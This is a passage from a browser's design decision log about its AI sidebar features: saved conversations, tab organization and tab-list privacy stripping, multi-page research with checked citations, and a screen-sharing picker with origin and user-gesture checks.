loading (with "Stop waiting") or not running (with "Start it…"), from the picker's reads and
main's events only.

**Why:** the wait is the only polling outside an open status UI, so it is tied to a user's
action and bounded in time, count and lifetime. It lives in main so that closing the picker
does not lose it, and a sidebar opened later still shows the result.

### D-133 — Start, stop and restart need the user's confirmation and are rate-limited (2026-12-03)

**Decision:** `ai:hub-control {id, configId, action, confirmation}` is allowed for Settings
(any configured hub) and the browser UI (enabled hubs only). A start or restart, and a stop
while an answer streams from that model in any window (`ChatService.isStreamingFrom`), first
answer `needs-confirmation` with a token main issued, and nothing is sent to the hub. The
token is 16 random bytes (hex), bound to the asking webContents, the hub, the config and the
action, good for 60 s and for one call (a call that does not match spends it too); main keeps
at most 64. The UI then asks, naming the model ("Start <name>? This loads the model into
memory or the GPU."; "An answer is streaming from <name>. Restart it anyway?…" or "…Stop it
anyway?" when main says one streams), with Cancel focused and key repeats ignored, and only
the call carrying the token is sent to the hub; an expired token gets a new question. One
action per config every 3 s, one at a time, and one start or restart per hub address (its
origin, shared by duplicate providers of one hub) every 3 s (`too-soon`). The hub's refusals
(a port in use, a missing model file) are shown as "LLM Hub refused: <reason>", cleaned as in
D-131.

**Why:** starting a model can take gigabytes of memory or the GPU for minutes, so it should
never happen from a stray click; stopping one mid-answer loses the answer. A token main issued
for this sender and action means a renderer cannot start a model by sending a flag: it must
first ask, and the UI shows that question. A compromised browser UI or Settings page could
still ask and answer itself; the token prevents accidents and replays, not that (the e2e tests
check that no request reaches the hub before the confirmation). The limits stop a renderer
from making the hub thrash, across configs and duplicate providers.

### D-134 — New-tab Ask AI says when a question waits for the page text confirmation (2026-12-03)

**Decision:** `newtab:ask-ai` gains the outcome `needs-confirmation`: the question went to the
window's chat, which holds it in the sidebar's page text confirmation card (D-122, D-124). The
page clears its input, as for `sent`, and says "Confirm in the AI sidebar: this chat holds page
text, so it asks before sending." This replaces reporting such a question as `sent` (D-124).

**Why:** "Asked in the AI sidebar" suggested the question had gone to the model when it was
waiting for the user's answer.

### D-135 — Regular windows' chats are saved by main in the profile (2026-12-03)

**Decision:** P3-1 keeps the AI sidebar's conversations of regular windows in the profile
database (migration 015: `ai_conversations` and `ai_messages`, `STRICT`, `WITHOUT ROWID`, the
messages keyed by conversation id and message id). Main writes them: a `ConversationStore`
(`src/main/ai/chat/conversation-store.ts`) over `AiConversationRepository`
(`src/main/storage/ai-conversation-repository.ts`), fed by the chat service from each
regular window's `ChatSession`. Renderers only list, open, rename and delete by id
(`chat:list-conversations`, `chat:open-conversation`, `chat:rename-conversation`,
`chat:delete-conversation`, browser UI only; `ai:count-conversations` and
`ai:delete-all-conversations`, Settings only). Private windows are unchanged from D-115: the
service never hands their sessions the store (`isPrivate ? undefined : deps.history`), and
main refuses them every `chat:*` history channel. The setting `ai.saveConversations`
(default on, settable by Settings) turns saving off: nothing is written or listed while it is
off (`saving: false`), what is stored stays until deleted, Settings offers to delete it, and
the sidebar says chats are not kept, as before. Turning it off writes each window's chat as
it is then (an answer still streaming as `stopped`, so no marker is left). A conversation that
gains a message while saving is off (or is started then) is **held**: it is never saved, also
after saving is turned on again (or the setting is reset), and its sidebar keeps saying it is
not kept; New chat or opening another conversation ends that. A window's kind (private or
regular) is fixed when its chat is created. This replaces D-115's "in memory only" for
regular windows.

**Why:** chats the user cannot find again after closing a window are the main gap left by
Phase 2. Main owning the writes keeps the bounds and the private-window rule in one place, and
renderers never hold more than the snapshot they show. A setting, on by default with an
explicit "not kept" state, matches what users expect from a browser's history while leaving
a way out. Saving a chat the sidebar said was not kept, because the setting changed later,
would break that promise.

### D-136 — Stored format, bounds and batching (2026-12-03)

**Decision:** a message row holds its role, its text and `data`, versioned JSON (`v: 1`)
validated by a strict zod schema on read: status, the model (provider and model ids plus the
display names at the time, so a removed provider's answers keep their label), truncation,
error, and `attachments`: a list (at most 16) of `page` or `selection` records with title,
URL, the text that was sent and its truncation. P3-1 writes one page per question; the list is
P3-2's and P3-3's seam. Writes are batched: a change schedules the conversation, and the store
writes it at most once a second, as a diff against fingerprints of what it last wrote (only
new or changed messages, and the ids the conversation has, so stored rows not among them are
deleted: an answer Regenerate replaced, rows a load skipped), in one transaction. A
streaming answer is written once as a marker (status `streaming`, no text) and again when it
ends, never per delta; a marker read back (the app crashed) becomes the error "This answer
was not finished" (`not-finished`). New chat, opening another conversation, closing the
window and quitting stop an answer first and write the final state at once (`stopped`). Reads
skip and log (problem kind only, never content) rows that fail the schema, are too large
(`text` past the answer bound, `data` past 6× the conversation bound) or are inconsistent (a
question with a model, an answer with a page), clean page titles and names again, and load at
most CHAT_LIMITS' conversation length; every row not loaded (skipped, or past a bound) is
deleted at the next write, so it never comes back in a later load. At most 500 conversations
are kept: creating one past that deletes the least recently changed, never one open in a
window. There is no pinning.

**Why:** one row per message with a JSON body keeps the schema small while letting later
milestones add attachment kinds under a version. Fingerprint diffs and a 1 s batch keep the
main thread's SQLite work small and independent of how fast a model streams. A marker means a
crash loses only the answer being written, and says so. Skipping bad rows keeps one damaged
message from hiding a whole conversation. A count cap bounds the profile without asking the
user to manage it; dropping what was least recently used matches browser history.

### D-137 — Titles come from the first question; renaming does not reorder (2026-12-03)

**Decision:** a conversation's title is its first question, cleaned like other chat labels
(control and bidi characters removed, whitespace collapsed) and cut at a word boundary to 60
code points with "…". The user can rename it from the list (at most 100 code points, cleaned
the same way in main; a title empty once cleaned is refused). Renaming does not change its
place in the list (`updated_at` stays). No model is asked to write titles.

**Why:** a model call per conversation would send the user's question somewhere they did not
choose, cost tokens and fail when no model is available. The first question is what users
recognise. A rename is not new activity, so it should not move the conversation to the top.

### D-138 — Search, paging, the two-window rule and consents after a reopen (2026-12-03)

**Decision:** the sidebar's list is newest first by `updated_at` (then id), 50 per page with a
keyset cursor. Search is a bounded `LIKE` (at most 64 characters, wildcards escaped) over
titles and message text, not the stored page text; SQLite's `LIKE` folds ASCII case only.
There is no FTS index. A conversation open in another regular window is **moved**: opening it
starts a new chat in the other window (its state written first), unless that window is
answering in it, which is refused (`busy`, "That chat is answering in another window"). A reopened
conversation restores its messages and page text, but not D-122's "already sent to this
destination" records: the first send after a reopen that carries page text to a remote
provider asks again; a stored "Don't ask again" still applies.

**Why:** a `LIKE` scan over at most 500 bounded conversations needs no shadow tables, which would keep copies of deleted text
that `secure_delete` does not reach. It runs on the main thread and costs O(text × query) in
the worst case: in a benchmark, about 11 ms per million characters for a 16-character query
and 43 ms for a 64-character one over repetitive text (123 ms at 200 characters, hence the
cap); ordinary text mismatches early and costs less. Searching page text would match pages
rather than what was said. Moving keeps exactly one live copy without a read-only mode; refusing while it
streams avoids stopping an answer the user is watching. Consents were given for a window's
live conversation; a reopen days later is a new decision.

### D-139 — Deleting conversations (2026-12-03)

**Decision:** the user can delete one conversation from the list (asked first, Cancel
focused), all of them from Settings → AI ("Delete all conversations…", asked first; also
offered when saving is turned off), and those changed in a time range through a new "AI
conversations" kind in Clear browsing data (`aiConversations`, optional in the request, off by
default in the dialog, using the history time range: whole conversations whose last change
falls in the range; "All time" and "Delete all" delete every row, whatever its time).
Deleting removes the messages first, then the conversation, inside `scrubbing()`
(`secure_delete` and a WAL checkpoint, as for logins and keys); every save runs the same way,
so an answer Regenerate replaced, a dropped row and the space an updated row frees are
overwritten too. The store keeps the ids it deleted (only ids that were stored) for its
lifetime and never writes them again, and a window showing a deleted conversation starts a
new chat. Removing a provider deletes nothing. Unknown ids are refused.

**Why:** conversations hold page text, which can be as sensitive as history, so deleting must
not leave it recoverable in free pages. Off by default in Clear browsing data keeps a routine
clear from wiping chats the user did not think of as browsing data. The tombstones stop a
window's pending write from bringing a deleted conversation back.

### D-150 — Tab organization starts from the tab strip's menu and uses the default model (2026-12-03)

**Decision:** "Organize Tabs with AI…" is an item in the tab strip's context menu (after "Add
Tab to New Group"), enabled when the window has at least two ungrouped, unpinned tabs. It is
the only entry point: no sidebar button, no command-menu entry and no app-menu item. It asks
the default model (D-118) and does not offer a model choice. Without a default model the
panel says so and offers "Open Settings" (Settings → AI); nothing is sent. Nothing leaves
the device before that click: opening the menu does nothing, and main starts the request
itself from the native menu's click handler (no renderer intent can start one). The result
shows in a panel drawn as a bar above the content area (as the shield panel and the bookmark
editor, D-099 and D-020), since native views paint over DOM popovers. "Name this group"
(optional in the plan) is not built.

**Why:** the tab strip is where tabs and groups are managed, and a native menu click can
only come from the user. One entry point and one model keep the confirmation and the
destination line unambiguous. Naming a single group can follow with the same parts if it is
wanted.

### D-151 — What a tab suggestion sends: numbered titles and stripped addresses (2026-12-03)

**Decision:** only the window's ungrouped, unpinned tabs on http(s) or `dainamo:` pages are
offered (pinned tabs are never grouped, D-064; existing groups are left as they are), in
strip order, at most 100 (the panel says how many were left out). Tabs on other schemes
(`about:`, `data:`, `file:`, `blob:`) are not offered at all: their titles can carry a
document's content or a file name, and without a title or address the model has nothing to
group them by. Each offered tab is sent as one line, `N. <title> — <address>`:

- `N` is a number from 1, never a tab id. Main keeps each number bound to the tab id, its
  webContents id and its sent address at the time of the request (D-154).
- The title is cleaned as chat labels are (one line, no control, bidi or zero-width
  characters), at most 120 characters. It is sent empty ("(no title)") when it could show
  the address: a page without `<title>` has Chromium's formatted URL as its title, query and
  fragment included. So a title is dropped when `committedTitle` finds it is the URL, when
  it is the host or starts with the host and `/`, `?` or `#` (with or without a scheme or
  `www.`, so a cut display title too), or when it contains the URL's whole non-empty query
  string or fragment, raw or decoded (a short fragment can hide an innocent title; the
  address still goes). An error page's title is never sent. `dainamo:` pages have fixed
  titles.
- The address is the host and path only, at most 160 characters. The scheme, user name and
  password, query and fragment are dropped, because queries and fragments often hold
  session tokens, search terms and one-time codes, and the host and path are enough to tell
  sites and sections apart. Each path segment also loses its `;` parameters
  (`;jsessionid=…`), and a segment that looks like a token becomes `…`: at least 24
  characters of `A-Z a-z 0-9 _ -` with both letters and digits (capability links, reset
  and invitation tokens, document ids, UUIDs). Words and slugs (no digits) and short ids
  stay. `dainamo:` pages send `dainamo://<host>`.

No page text, favicon, history or other window's tab is read. The list is one
`untrusted-text` part ("Titles and addresses of open browser tabs") in the user message,
framed per D-113; the system message holds only fixed instructions (the JSON shape and the
colour palette).

**Why:** titles and hosts are what a person uses to sort tabs, and they are the least
sensitive data that still works. Numbers keep the model from naming tab ids, so a reply can
only refer to tabs main offered. Titles are page-controlled text, so the framing keeps them
data.

### D-152 — Remote tab suggestions ask first; the choice is separate from page text's (2026-12-03)

**Decision:** the rule is D-122's (`needsPageConfirmation`): local models never ask. Before a
remote destination (a provider at an endpoint origin, LAN included) receives a tab list, the
panel asks "Send the titles and addresses of N tabs to <provider>?", with Cancel focused,
key repeats ignored and "Don't ask again for <provider>". The choice is stored in its own
table, `ai_tab_list_consents` (provider id, endpoint origin; migration 016, as P3-1 took
015), and is not shared with page text's `ai_page_consents`. Re-pointing or
removing a provider drops it, as for page text. A confirmation answered after the
destination changed sends nothing and asks again. The choice is stored only once the request
starts. Settings → AI shows it on the provider's card with "Ask again"
(`ai:ask-before-tab-lists`, Settings only). Private windows always ask, never offer the
checkbox and never store or use the choice.

**Why:** agreeing to send tab titles is not agreeing to send page text, and the reverse, so
each is asked and revoked on its own. Reusing D-122's rule and store keeps the two consistent
and tested once.

### D-153 — Model output: lenient extraction, strict validation, bounded (2026-12-03)

**Decision:**

- **Extraction:** the answer may wrap the JSON in a code fence or prose and may start with a
  `<think>` block. Main strips that block and tries the fenced blocks, then a few balanced
  `{`/`[` spans, in linear time, and parses with `JSON.parse`.
- **Validation:** the result must pass a zod schema: `{groups: [{name, color, tabs}]}` or a
  bare array of groups, at most 40 groups, names up to 200 characters, at most 200 numbers
  per group, integers or digit strings. Anything else is "did not answer with groups Dainamo
  could read" and nothing is applied.
- **Cleaning:** numbers not offered, or already used by an earlier group, are dropped; groups
  left empty are dropped, and at most 12 are kept. Names are cleaned as tab-group names (one
  line, no control, bidi or zero-width characters, at most 50 characters). Colours outside
  the palette get the next unused one. If no group is left, the panel says the model found no
  groups.
- **Bounds:** answers over 20,000 characters are stopped. Timeouts are 120 s to the first
  event, 60 s between events and 300 s in total (D-116). Cancel stops the request. At most two
  suggestions run at once across windows; a third gets "busy".

**Why:** local models often add prose or reasoning around JSON, so a strict parser would fail
them; a strict schema after a lenient search still means only well-formed, bounded data
reaches the preview.

### D-154 — Applying: only main's proposal, only the user's subset, only the same tabs (2026-12-03)

**Decision:** main keeps the proposal (its id, the numbered tabs and the groups) for the
window it was made in. The browser UI's intents are `tab-organizer:start {id, remember}`,
`tab-organizer:cancel {id}` and `tab-organizer:apply {id, groups: [{index, name, tabs}]}`,
plus `get-state`, all browser UI only and zod-bounded (at most 12 groups, numbers 1–100,
names up to 200 characters). Main checks that the id is the sender window's current panel
(otherwise `stale`), that start and apply come from the focused window, and limits each to
one per window per second (`too-soon`, as D-129). Apply's edits may only narrow the proposal:
each index once, each number once and only in the group the proposal put it in, with any new
name. Anything else is rejected as an invalid request and nothing is applied.

Apply makes each group with the existing tab-group operation, in one step. A tab is skipped if
it closed, moved to another window, was pinned or grouped, or now has a different webContents
than when the list was sent. A tab unloaded or loaded since (no webContents on one side) is
still the same tab and is kept. A tab whose stripped address (D-151) changed, so it
navigated to another page, is skipped too. The panel then says how many tabs were skipped. Tab groups
have no undo, so the preview says what Apply does ("puts the checked tabs into new groups; no
tab is closed or reloaded").

**Why:** the renderer never names a tab id, so a compromised browser UI can at most group
tabs main itself offered and the model proposed, in that window. Re-checking each tab at
apply means a closed tab never makes the number point at another one.

### D-140 — Which tabs "Add tabs" offers, and how they are read (2026-12-03)

**Decision:** the sidebar's "Add tabs" lists only the **sender window's** tabs, in strip
order (at most 500 listed), with title and host (main sends no icon; each row shows the
icon the window's own tab strip already has); not other regular windows' tabs, and a private
window lists only its own. Listing reads no page. The user checks tabs and chooses
"Attach"; main then reads each chosen tab with P2-3's isolated-world reader (D-120), in
parallel, applying D-121's refusals per tab (shown on the tab's row). Tab ids come from the
browser UI, so main resolves each one **within the sender window only**: an id of another
window's tab is `missing` and nothing is read. A message carries at most **8 pages**
(`MAX_PAGES_PER_MESSAGE`; a selection and a tab list do not count), refused past that as
`limit`. An unloaded tab (restored, or discarded for memory) says so, cannot be checked, and
offers "Load and attach": only that click loads it (the request names exactly that one
tab; `load` with several ids is refused), in the background without switching to it
(`TabManager.loadInBackground`), waiting at most 15 s for the load to stop before reading.
Site exceptions (`siteAllowed`) are checked on the saved address and again on where the
loaded tab ended up.
One "Add tabs" request per window runs at a time (`busy`), and a request whose conversation
was replaced meanwhile (New chat, another chat opened) attaches nothing. Attaching a tab that
already has a chip replaces that chip; attaching a selection replaces the earlier selection.

**Why:** one window is what the user is looking at, so its strip is the natural scope and
needs no extra rule for private windows (they never see regular tabs, and the reverse).
Resolving ids against the sender window means a compromised or confused browser UI cannot
pull text out of another window. Eight pages keep the request, the chips and the card
readable and bound the work one click can cause. Loading a discarded tab costs memory and a
network request the user did not ask for, so it needs its own click.

### D-141 — One page text budget per message, shared evenly (2026-12-03)

**Decision:** the pages and selections of one message share **100,000 characters**
(`MAX_MESSAGE_PAGE_TEXT`) on top of each page's own 60,000-character bound (D-121). The
budget is shared by water-filling (`shareBudget`): texts shorter than an even share keep
everything, and the rest split what is left equally. A send's shares are computed over
**exactly the attachments it carries**. The composer sends all of its chips, so the chips
show the shares over all of them (and, while a confirmation waits, over the send it holds):
the chip shows the cut text, its character count and that it was cut "to share the
message’s limit with the other attachments", so the preview is exactly what is sent. A quick
action (Summarize, a context-menu action) sends only its own page, which is not cut for chips
it does not carry. A send carries only the ids the user saw, each
must still be current (D-121), and a single stale or missing one refuses the whole send
(`page-changed`); stored attachments keep the cut text that was sent.

**Why:** 100,000 characters (about 25,000 tokens) fits the context of current local models
with room for the conversation, and is enough for several articles. Sharing evenly is
predictable and needs no model call to decide what matters; a short page is never cut to
make room for a long one. Computing over what is sent, and showing that, keeps what the
user previewed and what the provider receives identical.

### D-142 — "My open tabs": titles and stripped addresses, bounded (2026-12-03)

**Decision:** "My open tabs" attaches a list of the sender window's tabs on http(s) and
`dainamo:` pages, in strip order, at most 100 (the rest counted as "N more tabs are not
listed"), as one `untrusted-text` part ("Titles and addresses of open browser tabs") in the
user message, framed per D-113 and never in the system message. Each line is
`N. <title> — <address>`; no page text, favicon or history is read. Titles and addresses
follow P3-4's rules (D-151), implemented once in `src/shared/tab-list.ts`: the title is
cleaned, at most 120 characters, and dropped when it is or shows the address (its query or
fragment included) or the page is an error page; the address is host and path only, at most
160 characters, without scheme, credentials, query, fragment or `;` parameters, and with
token-like path segments shown as `…`. The chip lists every line before sending, expandable,
and the stored message keeps the list as sent.

**Why:** a question such as "which tab had the turbine article?" needs titles and hosts, not
page text. Query strings and fragments are where session tokens and search terms live.
Sharing P3-4's rules means one definition of what a tab list may reveal.

### D-143 — Page text and tab lists are separate choices; one card per send (2026-12-03)

**Decision:** D-122's rule applies to each kind of content: before page text or a tab list
first goes to a remote destination in a conversation, the sidebar shows **one** card that
names the provider and lists what goes: each page's title and host, "the titles and
addresses of N tabs", and the kinds earlier messages carry that this destination has not
received ("Page text and tab lists from earlier in this chat"). When earlier content goes
along, the card always shows the list, even if the new message carries a single page. The
checkbox's label and what it stores are the kinds asked about, new and earlier alike. "Don't ask again" is stored per kind: page text in
`ai_page_consents` (D-122), tab lists separately; the card asks only for the kinds that are
not yet allowed and its single checkbox stores each of those ("Don't ask again for
<provider> (page text and tab lists)"). Private windows always ask, offer no checkbox and
store nothing. Changing the attachments (removing one) drops a pending card. The tab-list
choice is P3-4's (D-152): the same `ai_tab_list_consents` row (provider id and endpoint
origin, migration 016) covers the chat's "My open tabs" and tab organization, and Settings →
AI's "Ask again" for tab lists revokes it for both. No second store and no new migration.

**Why:** agreeing to send tab titles is not agreeing to send page text, and the reverse
(D-152 makes the same split). Both features send the same stripped lines (D-142), so one
tab-list choice per provider fits both. One card per send avoids a chain of dialogs for one question,
and listing the items lets the user see exactly what leaves the device.

### D-144 — Stored message format version 2 (2026-12-03)

**Decision:** P3-1's stored message format (D-136) goes to version 2, which adds a
`tab-list` attachment (`tabs` of `{title, address}`, at most 100, and `leftOut`). Version 1
rows (pages and selections only) are still read. Messages are written as version 2; a
question can carry up to 16 attachments (unchanged). Titles and addresses read back are
cleaned again. No migration: the format lives in the JSON `data` column.

**Why:** a version per row lets old rows stay as they are. An older Dainamo refuses v2 rows
as `shape` rather than misreading them; under D-136 it skips them and deletes them at its
next write to that conversation, so opening a chat in an older build loses its v2 messages.

### D-145 — Research: open pages only, numbered in chip order, a request of its own (2026-12-03)

**Decision:** research (P3-3) answers one question across 2 to 8 attached pages. The
composer offers a "Research with sources" toggle (a button with `aria-pressed`, reachable by
Tab and Enter or Space) whenever two or more page chips are attached; it is disabled, with a
reason, while a selection or a tab list is attached too, and it turns itself off after a
research question goes, a new chat or an opened conversation. Main enforces the same rule: a
research send must list every attached chip, and they must all be pages (a selection or tab
list attached refuses it as an invalid request; a page chip it does not list, added
meanwhile, is `page-changed`). Plain sends are unchanged. The sources are exactly what the
chips
show: the pages main read (P3-2), cut to the message's shared budget (D-141), numbered
[1]…[n] in chip order. Nothing is fetched or opened: a source is a page that was already open.
The question is stored as a normal message carrying those pages, so follow-up questions
work as in P3-2. A research request carries only the question and its sources, not the rest
of the conversation; "Regenerate" on a research answer runs the research again over the
question's stored pages. `chat:research` takes the conversation id, the question and the
attachment ids; it is browser-UI only and refused for another window's conversation. A
window starts at most one research run per second: a research send, a confirmed research
card or "Regenerate" of a research answer within a second of the last run that started gets
`too-soon`; refusals (`busy`, `page-changed`, waiting for a card) do not count. The new-tab
page's Research card now says it works in the AI sidebar (plain text, not a control; D-127).

**Why:** numbering in the order the user arranged the chips makes citations predictable and
lets the UI show them before the answer exists. Earlier turns would add text the citations
cannot point at and push pages out of the budget. A toggle instead of a separate input keeps
one composer and keeps plain sends working by default.

### D-146 — One research request when the pages fit, with a fixed budget per location (2026-12-03)

**Decision:** a run makes one request with every source when their text together fits the
model's research budget: 24,000 characters of page text for a local model, 100,000 for a
remote one (the D-141 message budget, so a remote model always gets one request). The plan
ignores the question's length (at most 8,000 characters). Otherwise it goes per page
(D-147). The composer shows the plan before anything goes ("Research sends 1 request to
<model>", or "4 requests … one per page, then one to combine"). For e2e tests only,
`DAINAMO_E2E_RESEARCH_BUDGET` (100 to 1,000,000; ignored in packaged builds, which the
packaged smoke test checks) replaces both budgets.

**Why:** local servers such as Ollama often run with a small context and silently cut long
prompts from the front, which would drop sources without an error; a model's reported
context window is not reliable across servers and costs an extra request to read. A fixed,
conservative local budget is predictable and needs no request to decide.

### D-147 — Per-page research: bounded steps, framed notes, one confirmation, cancel (2026-12-03)

**Decision:** when the pages do not fit, each page gets one "step" request with only that
page's text (cut to the budget) and the question, asking for notes; then one final request
combines the notes. That is n + 1 requests, at most 9; at most 2 are in flight; a step times
out after 120 s without a first event, 60 s idle or 300 s in total, and a run after 20
minutes. Notes are cut to between 500 and 4,000 characters each (the budget shared by the
pages). In the final request each page's notes are an `untrusted-text` part labelled as
model output from source [n] that may be wrong; failed pages are named in main's own text
("Sources [2] could not be read; do not cite them"); nothing from a page or a model is in a
system message. A page whose step fails is reported in the sources list and the run goes on;
if every step fails the answer ends with `research-failed`. Progress shows "Reading page 2
of 5…" then "Writing the answer from 4 of 5 pages…". Stop aborts every request in flight
and starts no more. A run holds one slot of the app-wide stream gate for its whole length.
For a remote model the confirmation card (D-122, D-143) is shown once and names how many
requests go; it covers every request of the run. If the destination changes during a run
(another endpoint, or off the device), the run stops at once with `destination-changed`.

**Why:** a step that sees only its page cannot mix up sources, and the final request cites
by main's numbers. Bounds keep a run's cost and duration predictable. Notes are model output
derived from untrusted pages, so they are framed like page text. One card per run is what
the user agreed to; a changed destination is not.

### D-148 — Citations: checked in main, opened by number, never by a URL (2026-12-03)

**Decision:** a citation marker is `[n]` or `[n, m, …]` (1 to 8 numbers of 1 to 3 digits)
not followed by `(`, in the answer's Markdown text, never inside code or a link label. Main
and the renderer find markers with the same shared code (`src/shared/research.ts`) over the
same Markdown tree. Main resolves them when the answer ends: a marker is a citation only if
every number is a source whose text was sent (a failed per-page source was not); any other
marker is counted as invalid and rendered as the plain text the model wrote. Valid numbers
render as small buttons; under the answer the sources list shows each source's number,
title and host. A click sends `chat:open-citation` with the conversation id, the answer's
message id and the source number only. Main switches to the source's tab only if it is in
the sender window and still shows the same document that was read (D-121's binding: tab,
webContents, document and URL); otherwise it answers `moved-on` with the title and host, and
the UI offers "Open in new tab", which sends `chat:open-source` with the same three values.
Main opens the address it stored for that source, re-checked as an http(s) link (D-117), at
most once per second per window (counting only tabs that opened). The bindings live in
memory only: after a relaunch a
citation always offers the address.

**Why:** a renderer that can name a URL, or a model that can write one into a link, could
navigate anywhere; numbers that main resolves against what it sent cannot. Showing unknown
numbers as text keeps the answer honest without inventing a target. Model output never
navigates by itself: every switch or new tab is a user click.

### D-149 — Quote checks, and stored message format version 3 (2026-12-03)

**Decision:** text in straight or curly double quotes directly before a valid marker, in
the same run of text and at most 500 characters, is a quote. Main checks at most 50 quotes
per answer against the text sent for the cited sources (in the per-page path, the page text
of its step, not the notes): both sides are NFKC-normalized, lowercased, with quote marks
and dashes unified, invisible characters removed and whitespace collapsed, and matched by
Knuth–Morris–Pratt. The work is bounded, not just linear: at most 5,000,000 characters of
normalized source text are scanned per answer, and a source whose normalized text is more
than twice as long as what was sent (NFKC can expand one character to 18) is not checked. A
quote these bounds leave unchecked is shown without a mark; a quote checked and found in
none of its sources is marked "quote not found in the source". A marker counts as a citation
only when all of its numbers are sources that were sent: `[1, 9]` cites nothing. The stored
message format (D-136, D-144) goes to version 3, which adds
a nullable `research` record on answers: the sources (title, address, failed, cut), the
valid citation numbers, the invalid count, the quote checks, the request count and whether
it went per page. Notes and the text checked are not stored. Versions 1 and 2 are still
read; a question carrying a research record, numbers past its sources, a request count that
does not match `perPage` (1, or one per source plus one) or a source address that is not
http(s) is refused as inconsistent. No migration. Private windows store nothing (D-137).

**Why:** a quote check catches the most misleading kind of fabricated citation without a
second model call, and normalization avoids false alarms from typography. Storing the
results rather than the text keeps rows small and the check reproducible as shown.

### D-155 — Screen sharing: Dainamo's own picker on every platform (2026-12-03)

**Decision:** `getDisplayMedia()` is answered by a picker in the browser UI on macOS,
Windows and Linux. The display-media handler is installed with `useSystemPicker: false`.
The macOS 15+ system picker (`useSystemPicker: true`) is not used. Probed on Electron
45.5.0: when it is on, Electron shows the system picker without calling Dainamo's handler,
so main cannot check the origin, the user gesture, the window or the frame, and cannot keep
private windows out of the list. The picker lists screens and windows from
`desktopCapturer.getSources` plus the tabs main may offer (D-157). Audio: only a shared
tab's own audio, and only when the page asked for audio and the user leaves "Share tab
audio" ticked. No system audio: `audio: 'loopback'` exists on Windows only and would send
every app's sound. Linux Wayland was not tried: Electron lists through the
xdg-desktop-portal (PipeWire) there, which shows the portal's own dialog when listing, and
Dainamo's picker then offers what the portal returned. Site permission settings do not list
screen sharing, because nothing about it is stored.

**Why:** the checks that make a request safe to show (D-156) only work when main sees the
request. One picker on every platform gives one tested flow and one place to name the
origin.

### D-156 — Who may ask to share, and the two-phase check (2026-12-03)

**Decision:** Electron sends a `display-capture` permission request, and only a grant runs
the display-media handler. The request routes to screen sharing; it never reaches the
permission prompt or stored decisions. The picker is shown only when all of these hold:

- The caller is a tab's webContents.
- Its top-level page is a secure web origin (https, or http on loopback). Internal pages,
  `file:` and plain http are refused.
- The request comes from the top frame or a same-origin frame: both the frame's URL and
  its origin (Electron's `securityOrigin`) must be the top-level origin. Cross-origin
  iframes are refused even with `allow="display-capture"`. So is a sandboxed frame at a
  same-origin URL: its origin is opaque. Chromium in Electron 45 already refuses such a
  frame itself (`SecurityError`, e2e-checked), so this check is a second line. A request
  without an origin is refused.
- The tab is shown in its window, with no "Leave site?" dialog open.
- That window is focused.
- No other picker is open in that window.
- The page did not cancel in the last 3 s.
- The page holds transient user activation, read in isolated world 1118 within 1 s.

Refusals answer `false` (`NotAllowedError`). When the user shares, main arms that one request
and grants it. The display-media handler then checks:

- The frame's webContents is the armed one.
- The frame's URL, its origin (`frame.origin`, `"null"` when sandboxed) and the request's
  `securityOrigin` all match the origin the picker named.
- Video was requested.
- Electron reports a user gesture.

Otherwise it answers nothing (`AbortError`). The permission check handler keeps answering
`false` for `display-capture`.

**Legacy requests.** A grant during which Electron never called the handler is a legacy
`getUserMedia({ chromeMediaSource: 'desktop' })`. That would capture without the handler,
so main stops the renderer at once and logs a warning.

- **Detection** relies on Electron 45 calling the display-media handler synchronously
  inside `callback(true)` (probed). Were a later Electron to call it asynchronously, every
  grant would look legacy and its page would be stopped. That fails safe, and the e2e tests
  would show it.
- **What the user sees:** the tab shows "This page was stopped", saying the page tried to
  capture the screen in an unsupported way, instead of the generic crash panel, until it
  shows a new page.
- **How the renderer is stopped:**
  - `forcefullyCrashRenderer` ends it. On Linux that call only asks the renderer, over IPC,
    to crash itself, which a compromised renderer could ignore, so main also sends its OS
    process `SIGKILL` (by `getOSProcessId()`).
  - Other tabs of the same site that share that renderer process stop too.

**Why:** the gesture is only visible in the second phase, but the picker belongs before it,
so the gesture is checked on both sides. A legacy request cannot be refused after its grant.
Stopping its renderer is the only way to keep a page from capturing a screen the user did not
pick.

### D-157 — Picker contents, bounds and no remembered grants (2026-12-03)

**Decision:** each picker request lists:

- **Screens:** up to 16.
- **Windows:** up to 40. Private windows are left out, matched by native window id. The
  exclusion is read after each listing, so a private window opened meanwhile is left out
  too. If a private window's id cannot be read (as Wayland's portal ids might be), no
  window at all is offered. The real `getSources` ids were never checked against
  `getMediaSourceId` on any OS in tests. Regular Dainamo windows can be shared.
- **Tabs:** up to 40, same session only, the asking window's first. A tab row stands for
  the document the tab showed when listed: if the tab shows another page by the time the
  user shares, the request is refused (`gone`). A tab qualifies if it:
  - is http(s), loaded, not crashed and not the asking tab;
  - can render. A view never attached to a window gives no frames (probed:
    `getDisplayMedia` timed out with "Timeout starting video source").
    - On macOS, a view shown once keeps rendering after it is detached (probed: 40 frames
      in 2 s, `visibilityState` `visible`). So a background tab that was shown once
      qualifies.
    - On Windows and Linux (Aura), a detached view stops, as the first CI run showed:
      `getDisplayMedia` stayed pending for a background tab. There only a tab its window
      shows now qualifies, typically the front tab of another window.
    - If that tab is later hidden, the shared picture stops updating until it is shown
      again (not verified).
    - An offscreen attach was probed too: macOS reports it hidden, so it does not help.

The renderer sees opaque row ids (`screen-1`, `window-2`, `tab-3`) and never a desktop or
webContents id. Choosing an id main did not offer for that request is rejected. A shown row
has:

- a name: control, bidi, zero-width and line-separator characters removed, whitespace
  collapsed, at most 160 code points, with a fallback;
- a detail line: a tab's host;
- for a window, a name that is also what the page receives as the video track's label: it
  can read the cleaned title of the window it was given;
- for screens and windows, a 320×180 JPEG thumbnail of at most 80,000 data-URL characters.

The picker names the origin, focuses Cancel, closes on Esc, moves through rows with the arrow
keys, and enables Share only after a row is picked and the activation delay has passed.

A request gets exactly one answer:

- Share.
- Cancel.
- A 2-minute timeout.
- The window closing.
- The page navigating, crashing or closing.
- The tab being hidden or moved to another window.

Cancel and timeout start the 3 s cooldown. No grant is remembered: every call asks again,
and there is no "Always allow".

On macOS, `getMediaAccessStatus('screen')` decides how the picker lists:

- `granted`: lists screens and windows.
- `not-determined`: lists once, so macOS asks. Nothing listed is offered, and the picker
  shows the notice.
- Anything else: lists nothing.

The notice points to System Settings → Privacy & Security → Screen & System Audio Recording,
and has a button that opens that pane by its fixed `x-apple.systempreferences:` address.
Tabs are still offered, because tab capture needs no OS permission. No Info.plist key is
added: macOS has no usage-description string for screen recording.

**Why:** offering only ids main minted keeps a compromised UI from naming a window the user
never saw. Asking every time matches Chrome.

